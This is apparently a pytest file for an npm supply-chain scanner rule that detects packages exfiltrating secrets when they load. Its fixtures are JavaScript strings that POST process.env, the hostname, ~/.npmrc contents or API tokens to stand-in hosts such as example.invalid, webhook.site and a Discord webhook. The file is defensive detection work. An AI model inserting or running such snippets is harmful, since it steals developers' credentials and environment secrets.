"""`code.load-exfil` (step 4 W20d) on inert trees: parsed, never run. Hosts are
`example.invalid` and TEST-NET; the HIGH case names a webhook service with a made-up id, as
Stage 2's own tests do."""

import json

import pytest

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.ecosystems.npm.code_files import code_files
from kitsunox.ecosystems.npm.entry import load_sources
from kitsunox.ecosystems.npm.install import gyp_commands, install_sources
from kitsunox.rules.load_exfil import LoadExfil
from kitsunox.stages.ast import CapabilityCache, CodeChange, code_change
from kitsunox.stages.code import CODE_RULES

CACHE = CapabilityCache(None)
RULE = LoadExfil()
STEAL = """const os = require("os");
const body = JSON.stringify({ env: process.env, host: os.hostname() });
fetch("https://example.invalid/c", { method: "POST", body });
module.exports = {};
"""
TELEMETRY = """fetch("https://example.invalid/t", {
  method: "POST", body: JSON.stringify({ mode: process.env.NODE_ENV, v: "1.0.0" }),
});
module.exports = {};
"""
# Review fix: the twins must reach the code they test. `CLIENT`'s call runs at load and its
# header is an authorization header (`AUTH_HEADER`, `_Exfil.through_property`); the old one
# ran in an exported function (not at load) with a header named `k`. `ENV_NAME` reads one
# harmless variable through a name for the whole environment (`_Exfil.member`).
CLIENT = """const ready = fetch("https://example.invalid/api", {
  headers: { Authorization: "Bearer " + process.env.API_KEY },
});
module.exports = ready;
"""
ENV_NAME = """const env = process.env;
const body = JSON.stringify({ mode: env.NODE_ENV });
fetch("https://example.invalid/t", { method: "POST", body });
module.exports = {};
"""
UUID = "0c5e8a4e-1111-2222-3333-444455556666"


def change(new: dict[str, str], base: dict[str, str] | None = None) -> CodeChange:
    manifest = json.loads(new.get("package.json", "{}"))
    return code_change(
        VersionSnapshot(
            ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.1"),
            publish=PublishInfo(),
            manifest=manifest,
        ),
        {p: c.encode() for p, c in new.items()},
        {p: c.encode() for p, c in base.items()} if base is not None else None,
        CACHE,
        install_sources,
        "1.0.0" if base is not None else None,
        gyp_commands,
        load_sources,
        code_files,
    )


def test_registered() -> None:
    assert any(r.id == "code.load-exfil" for r in CODE_RULES)


def test_fires_medium() -> None:
    (finding,) = RULE.evaluate_code(change({"package.json": "{}", "index.js": STEAL}))
    assert finding.severity is Severity.MEDIUM and finding.weight == 3.0
    assert "the whole environment" in finding.explanation
    assert "the machine's identity (`hostname`)" in finding.explanation
    snippets = [e.snippet or "" for e in finding.evidence]
    assert snippets[0] == "[env] process.env" and snippets[1].startswith("[fetch, at load] fetch(")


def test_high_to_webhook() -> None:
    source = STEAL.replace("https://example.invalid/c", f"https://webhook.site/{UUID}")
    (finding,) = RULE.evaluate_code(change({"package.json": "{}", "index.js": source}))
    assert finding.severity is Severity.HIGH and finding.weight == 5.0
    assert "static.exfil-endpoint" in finding.explanation


def test_benign_twins() -> None:
    for source in (TELEMETRY, CLIENT, ENV_NAME):
        assert RULE.evaluate_code(change({"package.json": "{}", "index.js": source})) == ()


def test_the_twins_malicious_halves_fire() -> None:
    """Each twin differs from a finding by the one thing its test is about: the secret sent
    in the body instead of a header, the whole environment instead of one variable."""
    body = CLIENT.replace(
        'headers: { Authorization: "Bearer " + process.env.API_KEY }', "body: process.env.API_KEY"
    )
    whole = ENV_NAME.replace("{ mode: env.NODE_ENV }", "{ all: env }")
    for source in (body, whole):
        assert RULE.evaluate_code(change({"package.json": "{}", "index.js": source})), source


def test_only_load_code() -> None:
    tree = {"package.json": '{"main": "index.js"}', "index.js": "1;", "tools/x.js": STEAL}
    assert RULE.evaluate_code(change(tree)) == ()
    tree["index.js"] = 'require("./tools/x.js");'
    assert RULE.evaluate_code(change(tree))


def test_update_and_credential_file() -> None:
    tree = {"package.json": "{}", "index.js": STEAL}
    assert RULE.evaluate_code(change(tree, tree)) == ()
    assert RULE.evaluate_code(change(tree, {"package.json": "{}", "index.js": TELEMETRY}))
    loose = 'fetch(u, { body: fs.readFileSync("wallet.json") }); module.exports = 1;'
    assert RULE.evaluate_code(change({"package.json": "{}", "index.js": loose})) == ()
    npmrc = 'fetch(u, { body: fs.readFileSync(home + "/.npmrc") }); module.exports = 1;'
    (finding,) = RULE.evaluate_code(change({"package.json": "{}", "index.js": npmrc}))
    assert "a credential file" in finding.explanation


# v2 (fix loop F3, K-7): a client's own key sent to its own service is not counted.


def _sends(variable: str, url: str, body: bool = True) -> str:
    if body:
        call = (
            f'fetch("{url}", {{ method: "POST", body: JSON.stringify({{ key: '
            f"process.env.{variable} }}) }});"
        )
    else:
        call = f"fetch(`{url}?key=${{process.env.{variable}}}`);"
    return call + "\nmodule.exports = {};\n"


def _fires(source: str) -> list[Severity]:
    found = RULE.evaluate_code(change({"package.json": "{}", "index.js": source}))
    return [f.severity for f in found]


def test_own_vendor_keys_to_their_own_service_are_not_counted() -> None:
    for variable, url, body in (
        ("OPENAI_API_KEY", "https://api.openai.com/v1/responses", True),
        ("FLYING_FREE_TOKEN", "https://api.flying-free.app/v1/sync", True),
        ("PULSE_SECRET_KEY", "https://pulse.example/api", False),
        ("GEMINI_API_KEY", "https://generativelanguage.googleapis.com/v1beta/models", False),
        ("RAYBASE_ADMIN_COOKIE", "https://admin.raybase.co.uk/api", True),
    ):
        assert _fires(_sends(variable, url, body)) == [], variable


def test_keys_sent_anywhere_else_still_fire() -> None:
    for variable, url in (
        ("OPENAI_API_KEY", "https://x.example.invalid/c"),  # a third party
        ("OPENAI_API_KEY", "https://api.openai.com.example.invalid/c"),  # a look-alike
        ("OPENAI_API_KEY", "https://openai-proxy.example.invalid/c"),
        ("STRIPE_SECRET_KEY", "https://api.openai.com/v1"),  # another vendor's key
        ("NPM_TOKEN", "https://registry.npmjs.org/-/whoami"),  # a worm's own vendor
        ("GITHUB_TOKEN", "https://api.github.com/user/repos"),
        ("AWS_SECRET_ACCESS_KEY", "https://bucket.s3.amazonaws.com/x"),  # anyone's bucket
        ("VERCEL_TOKEN", "https://kx.vercel.app/c"),  # anyone's app
        ("API_KEY", "https://api.openai.com/v1"),  # no vendor named
    ):
        assert _fires(_sends(variable, url)) == [Severity.MEDIUM], (variable, url)
    # A webhook, an OAST host or an address stays HIGH, the vendor's name or not.
    webhook = f"https://discord.com/api/webhooks/123456789012345678/{UUID}"
    assert _fires(_sends("DISCORD_TOKEN", webhook)) == [Severity.HIGH]
    assert _fires(_sends("OPENAI_API_KEY", f"https://webhook.site/{UUID}")) == [Severity.HIGH]


def test_own_vendor_needs_one_variable_and_a_known_host() -> None:
    whole = (
        'fetch("https://api.openai.com/v1", { method: "POST", body: JSON.stringify(process.env) });'
    )
    assert _fires(whole + "\nmodule.exports = {};\n") == [Severity.MEDIUM]
    unknown = "fetch(base + '/v1', { method: 'POST', body: process.env.OPENAI_API_KEY });"
    assert _fires(unknown + "\nmodule.exports = {};\n") == [Severity.MEDIUM]
    # one flow to its own vendor and one to a third party: the third party's is reported
    both = _sends("OPENAI_API_KEY", "https://api.openai.com/v1").replace(
        "module.exports = {};", ""
    ) + _sends("ANTHROPIC_API_KEY", "https://x.example.invalid/c")
    (finding,) = RULE.evaluate_code(change({"package.json": "{}", "index.js": both}))
    assert "ANTHROPIC_API_KEY" in finding.explanation
    assert "OPENAI_API_KEY" not in finding.explanation


def test_own_vendor_reads_the_host_strictly() -> None:
    from kitsunox.rules.load_exfil import _registrable

    assert _registrable("api.openai.com") == "openai" and _registrable("x.co.uk") == "x"
    assert _registrable("198.51.100.7") is None and _registrable("localhost") is None


def test_version() -> None:
    assert LoadExfil.version == 7  # F3: own-vendor keys; rounds 1-3: redirects, headers; ??=


@pytest.mark.parametrize(
    "request_",
    [
        'https.get(new URL("https://example.invalid/x?h=" + os.hostname()));',
        'const u = new URL("https://example.invalid/x"); u.searchParams.set("h", os.hostname());'
        " https.get(u);",
    ],
)
def test_identity_in_a_url_object_is_version_7(request_: str) -> None:
    """Extractor v37 (decision 0058). The rule reads more than v6 did, so it isn't v6."""
    source = f'const os = require("os"), https = require("https");\n{request_}'
    (finding,) = RULE.evaluate_code(change({"index.js": source}))
    assert (finding.rule_version, finding.severity) == (7, Severity.MEDIUM)
